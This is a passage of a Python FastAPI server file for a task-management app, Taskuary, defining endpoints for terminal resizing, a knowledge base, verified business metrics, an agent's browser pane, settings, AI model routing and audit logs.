                    # Not ours to change. Tell this pane what the geometry actually is - and lift
                    # its curtain, which the owner's road does through the redraw barrier below.
                    await send_frame(geom_frame(t, False))
                    first_resize = False
                    await send_frame({'type': 'ready'})           # ...every time: a pane holding its frame for this answer lets go
                    continue
                if first_resize:
                    first_resize = False
                    # The rendered snapshot already hydrates a same-size reconnect. The old
                    # one-column wiggle forced Codex/Claude to repaint their entire TUI on every
                    # task switch, even when the geometry had not changed; large sessions then
                    # visibly replayed from the top for minutes. Same size means no child resize
                    # at all: reveal the snapshot and resume only live output.
                    if (int(rows), int(cols)) == (int(t.rows), int(t.cols)):
                        await send_frame({'type': 'ready'})
                        continue
                    # For a real geometry change, request exactly one resize. The child repaints
                    # asynchronously, so output beyond this boundary is the new live screen.
                    begin_redraw()
                elif (int(rows), int(cols)) == (int(t.rows), int(t.cols)):
                    # a kept pane coming back asks before it fits itself; already the right size, it still needs the answer
                    await send_frame(geom_frame(t, owns_geometry()))
                    await send_frame({'type': 'ready'})           # nothing will repaint: no frame to hold
                    continue
                else: begin_redraw()
                t.resize(rows, cols)
                # A real pty says it changed size (Term emits RESIZED, and every pane hears it); a general session and the demo's
                # replay change theirs silently, so the pane that just took the geometry was never told it owns it and went on
                # drawing at the old size (2026-10-15, Chat after the Wall). Say it to this pane directly.
                if not isinstance(t, hub_term.Term): await send_frame(geom_frame(t, owns_geometry()))
                # ...and the next session opens at this size instead of being grown into it. A store write: off the loop, and after
                # the pane's answer, so a store held by a sync never delays it (2026-10-23)
                await run_in_threadpool(hub_term.remember_geometry, store, rows, cols)
    except (WebSocketDisconnect, RuntimeError, ValueError):
        pass
    finally:
        if owns_geometry(): t.geom_owner = None        # the next pane to refit inherits the pty
        t.unsubscribe(q)
        if pump is not None: pump.cancel()
        input_pump.cancel()
        if redraw_quiet: redraw_quiet.cancel()
        if redraw_cap: redraw_cap.cancel()

# ── the knowledge base (knowledge.py): the card's Reindex button; searching goes through /api/tools/run (kb_search) ──
class ReindexBody(BaseModel): connector_id: int | None = None

@app.post('/api/knowledge/reindex')
def knowledge_reindex(body: ReindexBody):
    """Walk the Knowledge base card's sources now and refresh the index. Long for a big library -
    the response carries what was indexed, skipped, removed and any file that would not read."""
    from . import knowledge
    r = knowledge.reindex(store, body.connector_id)
    store.audit('connector', body.connector_id or 0, 'reindex', ACTOR, detail={k: v for k, v in r.items() if k != 'errors'})
    return {'ok': not r['errors'] or r['indexed'] > 0, **r}

@app.get('/api/knowledge/search')
def knowledge_search(q: str, limit: int = 8, connector_id: int | None = None):
    """Ranked passages for a question - what the card's search box shows."""
    from . import knowledge
    hits = knowledge.search(store, q, max(1, min(50, limit)), connector_id, said=(lost := []))
    return {'data': hits, 'said': lost}

@app.get('/api/knowledge/vectors')
def knowledge_vectors(connector_id: int):
    """The card's vector store and embedder as they stand (kbstores.status), and what it can pick (kbstores.choices). A read."""
    from . import kbstores
    c = store.get_connector(connector_id)
    if not c or c.get('Type') != 'knowledge': raise HTTPException(404, 'not a Knowledge base card')
    return {**kbstores.status(store, c), **kbstores.choices(store)}

@app.get('/api/knowledge/sources')
def knowledge_sources(connector_id: int):
    """The card's sources as they stand (a Connect beside one whose connection is not connected) and his document connections a source can
    come from, with what each lists - what the card's picker draws."""
    from . import knowledge
    c = store.get_connector(connector_id)
    if not c or c.get('Type') != 'knowledge': raise HTTPException(404, 'no such Knowledge base card')
    return {'sources': knowledge.standing(store, c), 'offered': knowledge.offered(store)}

class KbAddBody(BaseModel): connector_id: int | None = None; path: str; text: str | None = None; data: str | None = None

@app.post('/api/knowledge/add')
def knowledge_add(body: KbAddBody):
    """A file or a note he puts into the knowledge base on its card - the road an agent's kb_add takes (knowledge.run_kb_add)."""
    from . import knowledge
    try: head, out = knowledge.run_kb_add({'store': store, **body.model_dump(exclude_none=True)})
    except RuntimeError as e: return {'ok': False, 'error': str(e)}
    r = json.loads(out)
    store.audit('connector', r['connector_id'], 'kb_add', ACTOR, detail={'path': r['path']})
    return {'ok': True, 'said': head, **r}

# ── the semantic layer (semantic.py): business numbers proved against known ones ──
class MetricBody(BaseModel):
    Name: str | None = None; Label: str | None = None; Grain: str | None = None
    Definition: str | None = None; Spec: dict | None = None; Notes: str | None = None
    ConnectorId: int | None = None

class FixtureBody(BaseModel):
    """One number the owner already knows is right - the only thing that can prove a definition."""
    Scope: str | None = None; Period: str | None = None
    Expected: float; Tolerance: float | None = None; Source: str | None = None

class TryBody(BaseModel): scope: str | None = None; period: str | None = None

def _metric_row(m: dict) -> dict:
    return {**m, 'Spec': json.loads(m.get('SpecJson') or '{}'), 'fixtures': store.list_fixtures(m['MetricId'])}

@app.get('/api/semantic/metrics')
def metrics_list(status: str = None):
    """Every definition with its known numbers and whether they still reconcile."""
    from . import semantic
    return {'data': [_metric_row(m) for m in store.list_metrics(status)], 'minFixtures': semantic.MIN_FIXTURES}

@app.post('/api/semantic/metrics')
def metric_save(body: MetricBody):
    """Write (or rewrite) a definition. Saving NEVER makes it trusted - only check() does, and
    editing the spec of a verified metric puts it back to draft, because the proof was of the
    old query and nothing has proved the new one."""
    if not (body.Name or '').strip(): raise HTTPException(422, 'a metric needs a name')
    old = store.metric_by_name(body.Name)
    fields = {'Name': body.Name, 'Label': body.Label, 'Grain': body.Grain, 'Definition': body.Definition,
              'Notes': body.Notes, 'ConnectorId': body.ConnectorId}
    if body.Spec is not None: fields['SpecJson'] = json.dumps(body.Spec)
    if old and body.Spec is not None and json.dumps(body.Spec) != (old.get('SpecJson') or ''):
        fields['Status'] = 'draft'
    mid = store.save_metric({k: v for k, v in fields.items() if v is not None}, ACTOR)
    store.audit('metric', mid, 'save', ACTOR, detail={'name': body.Name, 'respec': bool(old and fields.get('Status'))})
    return _metric_row(store.get_metric(mid))

@app.delete('/api/semantic/metrics/{mid}')
def metric_delete(mid: int):
    if not store.get_metric(mid): raise HTTPException(404, 'no such metric')
    store.delete_metric(mid); store.audit('metric', mid, 'delete', ACTOR)
    return {'ok': True}

@app.post('/api/semantic/metrics/{mid}/fixtures')
def metric_add_fixture(mid: int, body: FixtureBody):
    if not store.get_metric(mid): raise HTTPException(404, 'no such metric')
    fid = store.add_fixture(mid, body.model_dump(), ACTOR)
    store.audit('metric', mid, 'fixture_add', ACTOR, detail={'scope': body.Scope, 'period': body.Period, 'expected': body.Expected})
    return _metric_row(store.get_metric(mid)) | {'fixtureId': fid}

@app.delete('/api/semantic/fixtures/{fid}')
def metric_drop_fixture(fid: int):
    store.delete_fixture(fid)
    return {'ok': True}

@app.post('/api/semantic/metrics/{mid}/try')
def metric_try(mid: int, body: TryBody = None):
    """Run the definition once WITHOUT recording anything - the exploration step. This is how a
    definition gets to the point of being worth proving: try it on a facility, look at the
    number, adjust the spec, try again."""
    from . import semantic
    m = store.get_metric(mid)
    if not m: raise HTTPException(404, 'no such metric')
    body = body or TryBody()
    try: return semantic.evaluate(store, m, body.scope, body.period)
    except Exception as e: raise HTTPException(422, str(e)[:400])

@app.post('/api/semantic/metrics/{mid}/check')
def metric_check(mid: int):
    """Re-prove it against every known number. The only road to 'verified' - and the road back."""
    from . import semantic
    if not store.get_metric(mid): raise HTTPException(404, 'no such metric')
    try: return semantic.check(store, mid, ACTOR)
    except ValueError as e: raise HTTPException(422, str(e))

# ── the agent's browser, beside its terminal (browserview.py) ──
@app.get('/api/terminals/{sid}/browser')
def terminal_browser(sid: str):
    """Is a browser open for this session, and on what page - read from agent-browser's state
    files, so the pane can appear when the agent opens a page and fold when it closes."""
    from . import browserview, terminal
    st = browserview.state(sid)
    # ...and the page it is on is kept against its task, so a restart reopens it (browserview.keep_page)
    tid = getattr(terminal.SESSIONS.get(sid), 'task_id', None)
    if tid and st.get('url'): browserview.keep_page(tid, st['url'])
    # ...with whether it is on his screen, the one fact his view draws by (browserview.pane)
    return {**st, **browserview.pane(store, tid, sid)}

class BrowserFoldBody(BaseModel): hidden: bool | None = True     # ...None: his Hide is over (browserview.fold)

@app.post('/api/terminals/{sid}/browser/hide')
def terminal_browser_hide(sid: str, body: BrowserFoldBody):
    "His Hide on the browser beside the chat, or his press on its chip to see it again - kept for the session's task (browserview.fold)."
    from . import browserview, terminal
    tid = getattr(terminal.SESSIONS.get(sid), 'task_id', None)
    got = browserview.fold(store, tid, sid, body.hidden)
    if tid: store._poke('task-changed', task_id=tid)
    return got

@app.post('/api/tasks/{task_id}/page/open')
def task_page_open(task_id: int):
    """His Open the page on the card of a step handed to him on a page: that page up beside the card (pagestep.open_page) - its run and its
    browser back where they had gone - or 409 with why."""
    from . import pagestep
    if not store.get_task(task_id): raise HTTPException(404, 'no such task')
    got = pagestep.open_page(store, task_id)
    if not got.get('ok'): raise HTTPException(409, got.get('why') or 'the page could not be opened')
    return got

@app.get('/api/tasks/{task_id}/browser/last')
def task_browser_last(task_id: int):
    """The page the task's browser view last showed, once its session has ended (browserview.keep_frame) - {} when it kept none. The
    frame rides as a data URL: one authenticated read, and an <img> needs no token in its address."""
    from . import browserview
    k = browserview.last_frame(task_id)
    if not k: return {}
    import base64
    try: src = 'data:image/jpeg;base64,' + base64.b64encode(k['path'].read_bytes()).decode()
    except OSError: return {}
    return {'url': k['url'], 'at': k['at'], 'src': src}

class SnapBody(BaseModel): task_id: int | None = None

@app.post('/api/terminals/{sid}/browser/snapshot')
def terminal_browser_snapshot(sid: str, body: SnapBody):
    """Keep the frame on the task record: a JPEG attachment plus a comment naming the page."""
    from . import browserview
    try: return browserview.snapshot(store, sid, ACTOR, body.task_id)
    except ValueError as e: raise HTTPException(422, str(e))

class OpenUrlBody(BaseModel):
    url: str

@app.post('/api/terminals/{sid}/browser/open')
def terminal_browser_open(sid: str, body: OpenUrlBody):
    """Navigate the pane the owner is watching. Theirs to drive: the agent is told to hand the
    keyboard over for a password or a 2FA code, and until now there was nowhere to hand it to."""
    from . import browserview
    try: return {'url': browserview.navigate(sid, body.url)}
    except ValueError as e: raise HTTPException(422, str(e))

class BrowserNavBody(BaseModel): act: str; tab: str = ''; url: str = ''

@app.post('/api/terminals/{sid}/browser/nav')
def terminal_browser_nav(sid: str, body: BrowserNavBody):
    "The view's own bar: Back, Forward, Reload, a tab closed or opened - on the session's real Chrome (browserview.nav)."
    from . import browserview
    try: return browserview.nav(sid, body.act, body.tab, body.url)
    except ValueError as e: raise HTTPException(422, str(e))

@app.post('/api/tasks/{task_id}/browser/open')
def task_browser_open(task_id: int, body: OpenUrlBody, request: Request):
    """A web link pressed in the task's chat: that page in the task's own browser, beside the chat - the Chrome its agent drives and sees -
    never his own browser, which neither Taskuary nor the agent can see (the owner, 2026-12-01). The app's own address is never opened there."""
    from . import browserview
    from urllib.parse import urlsplit
    if not store.get_task(task_id): raise HTTPException(404, 'no such task')
    u, loop = urlsplit(body.url.strip()), ('localhost', '127.0.0.1', '::1', request.url.hostname)
    try: ours = u.hostname in loop and (u.port or (443 if u.scheme == 'https' else 80)) == (request.url.port or 80)
    except ValueError: ours = False
    if ours: raise HTTPException(422, "that is Taskuary's own page - it opens in this window, not in the task's browser")
    got = browserview.open_link(store, task_id, body.url)
    if not got.get('ok'): raise HTTPException(409, got.get('why') or 'the page could not be opened')
    return got

class ViewportBody(BaseModel):
    w: int
    h: int

@app.post('/api/terminals/{sid}/browser/viewport')
def terminal_browser_viewport(sid: str, body: ViewportBody):
    """The pane says what shape it is; the page is rendered that shape, so there is no letterbox."""
    from . import browserview
    return {'set': browserview.set_viewport(sid, body.w, body.h)}

@app.websocket('/api/terminals/{sid}/browser/ws')
async def terminal_browser_ws(ws: WebSocket, sid: str):
    """agent-browser's screencast, relayed: frames out, the owner's input back when they take over.
    Same rule as the terminal socket."""
    from . import browserview
    if not _ws_ok(ws): return await ws.close(code=4401)
    await browserview.relay(ws, sid)

@app.get('/api/health')
def health():
    """Unauthenticated on purpose: a container HEALTHCHECK needs a pulse without the LAN token."""
    return {'ok': True}

@app.get('/api/demo')
def demo_state():
    """Is this a demo instance? The banner asks - and the first view, which opens on the demo's tour (demo.opens)."""
    return {'demo': demo.enabled(), 'owner': demo.OWNER if demo.enabled() else '', 'opens': demo.opens(store) if demo.enabled() else None}

@app.get('/api/build')
def build():
    """Which UI bundle is on disk right now.

    Taskuary updates underneath an open tab - a git pull, a rebuild, `pip install -U` - and the
    tab goes on running the JavaScript it loaded at breakfast. Every symptom of that looks like
    a bug that was already fixed, and the owner has no way to tell the difference from inside
    the page. So the page asks, and says "reload" when the answer stops matching what it loaded.
    """
    # `version` is the process; `disk_version` is pyproject.toml right now. They part company the
    # moment a pull bumps the number under a running server - and until the owner restarts, the
    # header pill, /api/version and the CLI banner all report the old one. The page says so.
    from . import _version
    try:
        html = (_web_root / 'index.html').read_text(encoding='utf-8')
        return {'asset': (re.search(r'assets/(index-[A-Za-z0-9_-]+\.js)', html) or [None, ''])[1],
                'version': _ver, 'disk_version': _version()}
    except OSError:
        return {'asset': '', 'version': _ver, 'disk_version': _version()}

@app.get('/api/connectors/catalog')
def connectors_catalog():
    """Every card, working or planned, from the one catalogue file both the tab and the report read."""
    from . import connectorcatalog
    return {'data': connectorcatalog.cards()}


@app.get('/api/assistant/blocks')
def assistant_blocks(source_id: int = None, blocks: str = None, taskuary: str = None):
    """What an Assistant report reads, priced. `source_id` names the report whose choice to resolve;
    absent means the declared defaults, which is what a new report starts from. `blocks` is the
    choice the owner is making RIGHT NOW, as JSON, before they have saved it - without it the card
    would price the saved report while showing the edited one, which is the kind of disagreement
    between a page and its data this whole feature exists to end.

    One resolution feeds both this and the run (assistantblocks.resolve), so the card cannot claim a
    read the payload never made. `cost` stays None until the brain's price is known - the money line
    is Task 3's, and a field that exists and says nothing beats a number that is a guess."""
    from . import assistantblocks as blk
    from .reports import runs_per_day
    cfg = {}
    if source_id:
        src = store.get_source(int(source_id))
        # a card that asks about a report that is not there must not be answered with the DEFAULTS:
        # it would show a confident picture of a configuration nobody saved
        if not src: raise HTTPException(404, f'no source {source_id}')
        try: cfg = json.loads(src.get('ConfigJson') or '{}')
        except ValueError: cfg = {}
        if cfg.get('type') != 'assistant': raise HTTPException(404, f"source {source_id} is a {cfg.get('type') or 'rest'} report, not a Factory")
    if blocks is not None:
        # the unsaved choice wins over the saved one. A malformed string is the owner's editor
        # mid-keystroke, not an attack: price the saved report rather than 400 at them.
        try: cfg = {**cfg, 'blocks': json.loads(blocks)}
        except ValueError: logger.debug('assistant blocks: the page sent a blocks value that is not JSON; pricing what is saved')
    if taskuary is not None:
        # the cards the owner is drawing RIGHT NOW (the page since 2026-09-20) - same rule as `blocks`
        try: cfg = {**cfg, blk.KEY: json.loads(taskuary)}
        except ValueError: logger.debug('assistant blocks: the page sent a taskuary value that is not JSON; pricing what is saved')
    chosen = blk.resolve(store, cfg)
    rows = blk.weighed(store, chosen, report_id=int(source_id) if source_id else None)
    # the live blocks are ON and cost nothing HERE, which is not the same as costing nothing. Named
    # so the card can say "and a live call to your calendar" instead of printing a total that reads
    # as zero for exactly the report that costs the most.
    unpriced = [{'id': r['id'], 'label': r['label']} for r in rows if r['on'] and r['live']]
    return {'data': rows, 'cards': blk.price_cards(rows, chosen), 'total_tokens': sum(r['tokens'] for r in rows if r['on']),
            'runs_per_day': runs_per_day(cfg), 'cost': None, 'unpriced': unpriced,
            'reads_taskuary': blk.reads_taskuary(chosen)}


@app.get('/api/audit/assistant')
def audit_assistant(limit: int = 60):
    """What the assistant changed, newest first - the rows its handlers audit as `assistant` (settings,
    reports, connections). Settings -> Configuration shows them - a record, with no undo (the owner, 2026-10-19)."""
    limit = max(1, min(limit, 200))      # SQLite reads LIMIT -1 as no limit at all
    rows = [r for r in store.list_audit(limit=max(limit * 5, 200)) if r.get('Actor') == 'assistant'][:limit]
    out = []
    for r in rows:
        try: d = json.loads(r.get('Detail') or '{}') if str(r.get('Detail') or '').startswith('{') else {'detail': r.get('Detail')}
        except ValueError: d = {'detail': r.get('Detail')}
        out.append({'when': r.get('CreatedAt'), 'entity': r.get('EntityType'), 'id': r.get('EntityId'), 'action': r.get('Action'), 'detail': d})
    return {'data': out}


def _settings_notes(key: str | None = None) -> dict:
    from . import remote_assistant, suggest
    notes = {}
    for name, read in ((suggest.BY, suggest.knob_notes), (remote_assistant.WALK_KEY, remote_assistant.walk_options)):
        if key is None or key == name: notes.update(read(store))
    return notes


def _normalize_setting(key: str, value: str) -> str:
    from . import settings_schema
    options = _settings_notes(key).get(key, {}).get('Options')
    try: return settings_schema.normalize(key, value, options)
    except ValueError as e: raise HTTPException(422, str(e)) from e


@app.get('/api/settings')
def settings():
    """Every knob, with the value it SHIPS with beside the value it has.

    "Explain them better" starts with the one fact no description contained: what this was before
    you touched it (the owner, 2026-09-16). Writing that into 55 description strings would be 55
    places to drift out of step with store.DEFAULT_SETTINGS; the page reads it from the same dict
    the install was seeded from, so it cannot disagree with what actually shipped."""
    from .store import DEFAULT_SETTINGS
    # `assistant_notes*` is a check's private memory of its own last run, one key per report
    # (assistant.notes_key) - bookkeeping, not a knob, however many reports there are
    rows = [s for s in store.list_settings() if s['Name'] not in ('ingest_status', 'assistant_last_run', 'pane_geometry', 'pane_theme')
            # ...nor is what a scheduled report last read (render_report: the hash of its rows)
            and not s['Name'].startswith(('report_last_run:', 'report_read_mark:', 'assistant_notes'))]
    from .repochoice import FOLDERS_KEY, default_folders
    # ...a blank folder list means the usual homes for code that exist on THIS machine, so that is what it shipped as here
    shipped = lambda k: '\n'.join(default_folders()) if k == FOLDERS_KEY else DEFAULT_SETTINGS.get(k)
    # ...and what holds for a knob on this install now (suggest.knob_notes: the decision-model cards Suggestions by offers, or none)
    from . import suggest
    notes = _settings_notes()
    if notes[suggest.BY]['Options'] == [suggest.OFF]:
        rows = [r for r in rows if r['Name'] != suggest.BY]
    return {'data': [{**r, 'Default': shipped(r['Name']), **notes.get(r['Name'], {})} for r in rows]}

@app.patch('/api/settings')
def set_setting(body: SettingBody):
    from . import aidefaults, suggest
    value = _normalize_setting(body.name, body.value)
    prev = store.get_setting(body.name)
    # the owner's name and address go through the one door that also turns them into {{owner}} tokens in the docs - set here
    # plainly, triage and every agent went on reading the template's John Smith beside the new name (the email walk, 2026-10-29)
    if body.name == 'owner_name' and str(value or '').strip(): store_mod.set_owner(store, str(value).strip(), None, ACTOR)
    elif body.name == 'owner_email': store_mod.set_owner(store, (store.get_setting('owner_name') or '').strip(), str(value or ''), ACTOR)
    elif body.name in aidefaults.MODEL_OF: aidefaults.keep_model(store, body.name, value, ACTOR)   # a model, with the brain it is for
    else: store.set_setting(body.name, value, ACTOR)
    if body.name == suggest.BY: suggest.forget()
    store.audit('setting', 0, 'set', ACTOR, detail={'key': body.name, 'from': prev, 'to': value})   # as the chat's setting.set does
    if body.name == hub_agents.DEV_MODE: live_bus.emit(live_bus.FEED)
    # the share-only listener follows its switch and its port at once (sharing.sync_listener)
    if body.name in ('share_links_lan', 'share_port'):
        from . import sharing
        why = sharing.sync_listener(store)
        if why: return {'ok': True, 'warning': why}
    return {'ok': True}

class CombineBody(BaseModel): level: int

@app.get('/api/combine')
def combine_levels():
    "Each connection type's combine level, 1 keep separate .. 5 combine - what triage is told about this connection (combine.py)."
    from . import combine
    return {'data': combine.levels(store, [c.get('Type') for c in store.list_connectors()]), 'default': combine.BASE}

@app.get('/api/combine/{kind}')
def combine_level(kind: str):
    from . import combine
    return {'kind': combine.kind(kind), 'level': combine.level(store, kind), 'default': combine.default(kind)}

@app.put('/api/combine/{kind}')
def set_combine_level(kind: str, body: CombineBody):
    from . import combine
    prev = combine.level(store, kind)
    try: n = combine.set_level(store, kind, body.level, ACTOR)
    except ValueError as e: raise HTTPException(422, str(e))
    store.audit('setting', 0, 'set', ACTOR, detail={'key': combine.KEY + combine.kind(kind), 'from': prev, 'to': n})
    return {'ok': True, 'kind': combine.kind(kind), 'level': n}

@app.get('/api/assistant/doorways')
def assistant_doorways():
    """Where the assistant can be reached, per channel - for Settings -> Phone & chats - and the walk handed to one right now, if any."""
    from . import remote_assistant
    return {'data': remote_assistant.doorway_state(store),
            'standing': store.get_setting('phone_assistant') == '1', 'handoff': remote_assistant.walk_status(store)}

class DoorwayBody(BaseModel):
    channel: str
    chat: str = ''

class ListensBody(BaseModel):
    channel: str
    listens: str

@app.post('/api/assistant/doorways')
def set_assistant_doorway(body: DoorwayBody):
    """Give the assistant a chat on that channel, or '' to take it back."""
    from . import remote_assistant
    was = next((remote_assistant.chat_of(c) for c in store.connectors_by_type(body.channel, with_secret=True) or [] if c and c.get('Active')), '')
    try: out = remote_assistant.use_chat(store, body.channel, body.chat)
    except ValueError as e: raise HTTPException(422, str(e))
    # ...and a chat just picked says hello (A4): picking it sent nothing - on every channel, the WhatsApp card's pick included (walk 6). Off the
    # request - a slow bot never holds the page
    if out.get('chat') and out['chat'] != was:
        def hello():
            try: remote_assistant.hello_chat(store, body.channel, out['chat'])
            except Exception as e: logger.warning(f'{body.channel}: the hello to the chosen chat did not go - {e}')
        threading.Thread(target=hello, daemon=True, name=f'{body.channel}-hello').start()
    return out

@app.post('/api/assistant/doorways/test')
def test_assistant_doorway(body: DoorwayBody):
    """Send only to the current private chat. A test must not replace an open poll."""
    from . import remote_assistant as ra
    c = ra.doorway(store, body.channel) if body.channel in ra.CHANNELS else None
    if not c or ra.chat_of(c) != body.chat:
        raise HTTPException(422, 'Check your private chat and listening setting.')
    try:
        ra.send(store, body.channel, body.chat, 'Test message from Taskuary. Your phone can receive messages here.',
                c['ConnectorId'], asked=True)
    except RuntimeError as e: raise HTTPException(502, str(e))
    return {'sent': True}


@app.post('/api/assistant/doorways/listens')
def set_assistant_listens(body: ListensBody):
    """When that channel may listen: any time, or only while a walk is handed to it."""
    from . import remote_assistant
    try: return remote_assistant.set_listens(store, body.channel, body.listens)
    except ValueError as e: raise HTTPException(422, str(e))

@app.get('/api/ai/routes')
def ai_routes(task: int = None, limit: int = 20):
    """The newest brain routes - which AI each call ran on and why - for one task or all. Read-only; no prompt or answer is kept."""
    if task is None: return {'routes': _brainroute().recent(store, limit=max(1, min(int(limit), 200)))}
    return {'routes': store.brain_routes(task, limit=max(1, min(int(limit), 200)))}


@app.get('/api/storage')
def storage():
    """HOW MUCH OF THIS COMPUTER TASKUARY USES (the owner, 2026-12-11: "We can't have just never ending size of the data.."): the daily cleanup's
    last survey of both homes and what it removed, said in one line (retention.storage_line) - read-only, never a walk of the disk here."""
    from . import retention
    from . import backups
    return {**retention.storage_line(store), 'backup_warning': backups.warning()}


@app.get('/api/ai/today')
def ai_today():
    """WHAT THE AI DID TODAY (the owner, 2026-11-10: "they spent 25 dollars in one day?"): calls and tokens in, of which cached, and out, by
    job - every call counted, an agent's every step too - and the day's ceiling for work nobody asked for, with how much of it is used."""
    from . import aiusage, brainroute as br
    v = str(store.get_setting(br.AUTO_CAP_KEY) or '').strip()
    return {'jobs': aiusage.today(store), 'calls': br.calls_today(store), 'ceiling': int(v) if v.isdigit() else br.AUTO_CAP,
            'held': br.auto_held(store)}


@app.get('/api/tasks/{tid}/ai-used')
def task_ai_used(tid: int):
    """Every AI call and agent run on this task - when, the job, model, quick/normal/hard, tokens and time - for its "AI used" fold."""
    from . import aiusage
    return aiusage.for_task(store, tid)


class RouteRulesBody(BaseModel):
    mode: str = None                    # 'fixed' | 'auto'; None = leave alone
    rules: list = None                  # the whole ordered list; None = leave alone
    cap: str = None                     # strong calls a day; '' = no cap; None = leave alone
    by_level: dict = None               # {quick|normal|hard: {pick, model}} - an AI per level; {} = the cards'; None = leave alone


@app.get('/api/ai/route_rules')
def ai_route_rules():
    """The router's part of Settings: the mode line, the rules as sentences with their switches, the day's cap and what used it."""
    return _brainroute().panel(store)


@app.post('/api/ai/route_rules')
def set_ai_route_rules(body: RouteRulesBody):
    try: out = _brainroute().set_panel(store, body.mode, body.rules, body.cap, ACTOR, body.by_level)
    except ValueError as e: raise HTTPException(422, str(e))
    store.audit('setting', 0, 'route_rules', ACTOR, detail={k: v for k, v in (('mode', body.mode), ('cap', body.cap)) if v is not None}
                | ({'rules': len(body.rules)} if body.rules is not None else {})
                | ({'by_level': sorted(body.by_level)} if body.by_level is not None else {}))
    return out


class JudgedBody(BaseModel):
    difficulty: str = None              # quick | standard | hard
    data_class: str = None              # ordinary | sensitive


@app.post('/api/tasks/{task_id}/judged')
def correct_judged(task_id: int, body: JudgedBody, background: BackgroundTasks = None):
    """The owner's correction of how hard a task's work is, or what data it carries. It stands over triage's next reading, and
    it teaches triage the way every other correction does (routingmemory) - the next message like it is judged with it in view."""
    if not store.get_task(task_id): raise HTTPException(404, 'task not found')
    if body.difficulty not in (None, 'quick', 'standard', 'hard'): raise HTTPException(422, 'difficulty is quick, standard or hard')
    if body.data_class not in (None, 'ordinary', 'sensitive'): raise HTTPException(422, 'the data is ordinary or sensitive')
    v = {k: x for k, x in (('difficulty', body.difficulty), ('data_class', body.data_class)) if x}
    if not v: raise HTTPException(422, 'say what to correct')
    store.judge_task(task_id, v, 'owner')
    from . import routingmemory
    title = ' '.join(str((store.get_task(task_id) or {}).get('Title') or '').split())[:80]
    for k, x in v.items():
        # ...and, when it is news, what it says about the owner in words: how hard work like this is for them, what data it carries
        if routingmemory.learn_correction(store, task_id, k, x, ACTOR):
            _teach_line(task_id, k, f'"{title}" - the owner says ' + (f'the work is {x}' if k == 'difficulty' else f'its data is {x}'), background)
    store.audit('task', task_id, 'judged', ACTOR, detail=v)
    return {'judged': _brainroute().judged(store, task_id)}


@app.get('/api/ai/defaults')
def ai_defaults():
    """The three AI defaults with the model each will ACTUALLY run, and which screen owns it."""
    from . import aidefaults
    return aidefaults.state(store, cfg)


@app.get('/api/ai/models/{connector_id}')
def ai_models(connector_id: int):
    """Model ids the connector's own key can call, read from the provider (10 min cache, llm.connector_models). Failure is a 200
    with `error`: the picker falls back to its typed box, so a provider without a list endpoint costs nothing."""
    from . import llm
    out = llm.connector_models(store, connector_id, for_picker=True)
    if out is None: raise HTTPException(404, 'no such AI connector')
    return out


class AiDefaultBody(BaseModel):
    slot: str
    value: str = None                   # None = leave the brain/agent alone, only touch the model
    model: str = None                   # None = leave alone; '' = clear back to the provider default
    effort: str = None
    sensitive_ok: bool = None           # None = leave alone; the owner's "may read sensitive data" mark on this brain


@app.post('/api/ai/defaults')
def set_ai_default(body: AiDefaultBody):
    from . import aidefaults
    try: return aidefaults.apply(store, cfg, body.slot, body.value, body.model, body.effort, ACTOR, sensitive=body.sensitive_ok)
    except ValueError as e: raise HTTPException(422, str(e))


@app.get('/api/audit/verify')
def verify(): return store.verify_audit_chain()
